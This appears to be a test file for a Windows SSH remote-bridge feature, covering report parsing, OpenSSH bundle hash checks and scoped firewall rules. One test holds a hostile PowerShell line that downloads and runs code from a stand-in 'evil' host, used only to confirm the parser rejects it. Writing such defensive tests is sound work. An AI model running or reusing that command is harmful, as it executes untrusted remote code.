import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { test } from "node:test";
import ts from "typescript";

function loadTsModule(path) {
  const source = readFileSync(path, "utf8");
  const { outputText } = ts.transpileModule(source, {
    compilerOptions: { module: ts.ModuleKind.CommonJS, target: ts.ScriptTarget.ES2022 },
  });
  const mod = { exports: {} };
  const fn = new Function("exports", "require", "module", outputText);
  fn(mod.exports, () => {
    throw new Error("unexpected require");
  }, mod);
  return mod.exports;
}

const help = loadTsModule("src/features/remote-bridge/windows-connection-help.ts");
const setup = loadTsModule("src/features/remote-bridge/windows-ssh-setup.ts");

test("DF-CLOSE-05: structured JSON v1 report parses Win10/11 multi-NIC IPv4/IPv6, dedupes, ignores claimed fingerprints", () => {
  const payload = {
    version: 1,
    computerName: "WORKSTATION-WIN11",
    currentAccount: "CONTOSO\\alice",
    localUsername: "alice",
    accountSource: "Domain",
    isAdmin: true,
    osBuild: 22631,
    cpuArch: "AMD64",
    sshdStatus: "Running",
    sshdStartType: "Automatic",
    sshdPorts: [2222, 2222],
    firewallReadable: true,
    hostKeyFingerprint: "SHA256:UNTRUSTED_CLAIMED_SHOULD_BE_IGNORED",
    candidates: [
      { interfaceAlias: "Wi-Fi", networkProfile: "Public", addressFamily: "IPv4", ip: "192.168.1.44", sshUser: "CONTOSO\\alice" },
      { interfaceAlias: "Wi-Fi", networkProfile: "Public", addressFamily: "IPv4", ip: "192.168.1.44", sshUser: "CONTOSO\\alice" },
      { interfaceAlias: "Ethernet", networkProfile: "Private", addressFamily: "IPv6", ip: "fd00::12%14", sshUser: "CONTOSO\\alice" },
      { interfaceAlias: "Loopback", networkProfile: "Public", addressFamily: "IPv4", ip: "127.0.0.1", sshUser: "CONTOSO\\alice" },
      { interfaceAlias: "LinkLocal", networkProfile: "Public", addressFamily: "IPv6", ip: "fe80::1%12", sshUser: "CONTOSO\\alice" },
    ],
  };
  const raw = [
    "ComputerName      : WORKSTATION-WIN11",
    help.WINDOWS_REPORT_BEGIN_MARKER,
    JSON.stringify(payload),
    help.WINDOWS_REPORT_END_MARKER,
  ].join("\n");

  const parsed = help.parseWindowsConnectionReport(raw);
  assert.equal(parsed.ok, true);
  assert.equal(parsed.report.format, "json");
  assert.equal(parsed.report.computerName, "WORKSTATION-WIN11");
  assert.equal(parsed.report.accountSource, "Domain");
  assert.equal(parsed.report.osBuild, 22631);
  assert.equal(parsed.report.cpuArch, "amd64");
  assert.deepEqual(parsed.report.sshdPorts, [2222]);
  assert.equal(parsed.report.candidates.length, 2, "must dedupe and filter loopback/link-local");
  assert.equal(parsed.report.candidates[0].destination, "CONTOSO\\alice@192.168.1.44");
  assert.equal(parsed.report.candidates[0].port, 2222);
  assert.equal(parsed.report.candidates[1].destination, "CONTOSO\\alice@[fd00::12]");
  assert.equal("hostKeyFingerprint" in parsed.report, false, "must never accept claimed fingerprints");
  assert.ok(parsed.report.warnings.includes("unverifiedCandidateData"));
  assert.ok(parsed.report.warnings.includes("pinNotSupported"));
  assert.ok(parsed.report.warnings.includes("adminUsesSharedAuthorizedKeys"));
});

test("DF-CLOSE-05: Entra account strips sshUser and flags entraUnsupported; legacy text report parses cleanly", () => {
  const legacy = [
    "ComputerName      : DESKTOP-ENTRA",
    "CurrentAccount    : AzureAD\\Bob",
    "LocalUsername     : Bob (Source: Microsoft Entra)",
    "OSBuild / Arch    : 19045 / AMD64",
    "OpenSSH (sshd)    : NotFound (may be not installed)",
    "DefaultSSHPort    : 22",
    "  - [Ethernet | Private | IPv4] 10.0.0.25",
  ].join("\n");
  const res = help.parseWindowsConnectionReport(legacy);
  assert.equal(res.ok, true);
  assert.equal(res.report.format, "legacyText");
  assert.equal(res.report.accountSource, "MicrosoftEntra");
  assert.equal(res.report.candidates[0].sshUser, null);
  assert.equal(res.report.candidates[0].destination, "10.0.0.25");
  assert.ok(res.report.warnings.includes("entraUnsupported"));
  assert.ok(res.report.warnings.includes("sshdNotFound"));
});

test("DF-CLOSE-05: rejects empty, oversized (>32KB), control-char, and injected shell reports", () => {
  assert.deepEqual(help.parseWindowsConnectionReport("   "), { ok: false, error: "empty" });
  assert.deepEqual(help.parseWindowsConnectionReport("A".repeat(40 * 1024)), { ok: false, error: "oversized" });
  assert.deepEqual(help.parseWindowsConnectionReport("hello\u0007world"), { ok: false, error: "unsafeContent" });
  assert.deepEqual(
    help.parseWindowsConnectionReport("Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil')"),
    { ok: false, error: "unsafeContent" },
  );
  assert.deepEqual(help.parseWindowsConnectionReport("{\"version\": 99}"), { ok: false, error: "invalidFormat" });
});

test("DF-CLOSE-05: offline OpenSSH bundle rejects existing sshd, wrong arch, bad/mismatched SHA-256, unsafe formats; generates verified commands", () => {
  const validSha = "a".repeat(64);
  const otherSha = "b".repeat(64);

  assert.deepEqual(
    setup.validateOfflineOpenSshBundle({
      packagePath: "C:\\Temp\\OpenSSH-Win64.zip",
      targetArch: "amd64",
      observedSha256: validSha,
      expectedSha256: validSha,
      existingSshdInstalled: true,
    }),
    { ok: false, reason: "alreadyInstalled" },
  );
  assert.deepEqual(
    setup.validateOfflineOpenSshBundle({
      packagePath: "C:\\Temp\\OpenSSH-Win64.zip",
      targetArch: "arm64",
      observedSha256: validSha,
      expectedSha256: validSha,
    }),
    { ok: false, reason: "archMismatch" },
  );
  assert.deepEqual(
    setup.validateOfflineOpenSshBundle({
      packagePath: "C:\\Temp\\OpenSSH-Win64.zip",
      targetArch: "amd64",
      observedSha256: validSha,
      expectedSha256: otherSha,
    }),
    { ok: false, reason: "sha256Mismatch" },
  );
  assert.deepEqual(
    setup.validateOfflineOpenSshBundle({
      packagePath: "C:\\Temp\\unknown-installer.exe",
      targetArch: "amd64",
      observedSha256: validSha,
      expectedSha256: validSha,
    }),
    { ok: false, reason: "unsupportedFormat" },
  );
  assert.deepEqual(
    setup.validateOfflineOpenSshBundle({
      packagePath: "C:\\Temp\\..\\OpenSSH-Win64.zip",
      targetArch: "amd64",
      observedSha256: validSha,
      expectedSha256: validSha,
    }),
    { ok: false, reason: "invalidPath" },
  );

  const cabOk = setup.validateOfflineOpenSshBundle({
    packagePath: "D:\\Offline\\OpenSSH-Server-Package~31bf3856ad364e35~amd64~~.cab",
    targetArch: "amd64",
    observedSha256: validSha,
    expectedSha256: validSha,
  });
  assert.equal(cabOk.ok, true);
  assert.equal(cabOk.format, "fodCab");
  assert.match(cabOk.installCommand, /Add-WindowsCapability -Online -Name 'OpenSSH\.Server~~~~0\.0\.1\.0' -Source 'D:\\Offline' -LimitAccess/);
  assert.match(cabOk.installCommand, /Get-FileHash/);

  const zipOk = setup.validateOfflineOpenSshBundle({
    packagePath: "C:\\Temp\\OpenSSH-Win64.zip",
    targetArch: "amd64",
    observedSha256: validSha,
    expectedSha256: validSha,
  });
  assert.equal(zipOk.ok, true);
  assert.equal(zipOk.format, "win32Zip");
  assert.match(zipOk.installCommand, /install-sshd\.ps1/);
});

test("DF-CLOSE-05: firewall readiness detects explicit Block rules over Allow, preserves Public, never allows Any", () => {
  const blocked = setup.diagnoseWindowsSshReadiness({
    capabilityState: "Installed",
    serviceStatus: "Running",
    listeningPorts: [22],
    networkProfile: "Public",
    firewallRules: [
      {
        name: "OpenSSH-Server-In-TCP",
        enabled: true,
        direction: "Inbound",
        action: "Allow",
        profiles: ["Any"],
        protocol: "TCP",
        localPorts: [22],
        remoteAddresses: ["Any"],
      },
      {
        name: "Block-SSH-Public",
        enabled: true,
        direction: "Inbound",
        action: "Block",
        profiles: ["Public"],
        protocol: "TCP",
        localPorts: [22],
        remoteAddresses: ["Any"],
      },
    ],
  });
  assert.equal(blocked.status, "firewallBlocked");
  assert.equal(blocked.canGenerateChangeCommand, false);
  assert.equal(blocked.keepPublicRecommended, true);

  assert.equal(setup.buildScopedFirewallRulePlan({ clientIp: "Any", sshPort: 22, networkProfile: "Public" }), null);
  assert.equal(setup.buildScopedFirewallRulePlan({ clientIp: "192.168.1.0/24", sshPort: 22, networkProfile: "Public" }), null);
  const scoped = setup.buildScopedFirewallRulePlan({ clientIp: "192.168.1.15", sshPort: 2222, networkProfile: "Public" });
  assert.ok(scoped);
  assert.match(scoped.addCommand, /-Profile Public -LocalPort 2222 -RemoteAddress '192\.168\.1\.15'/);
  assert.doesNotMatch(scoped.addCommand, /RemoteAddress\s+Any/i);
});
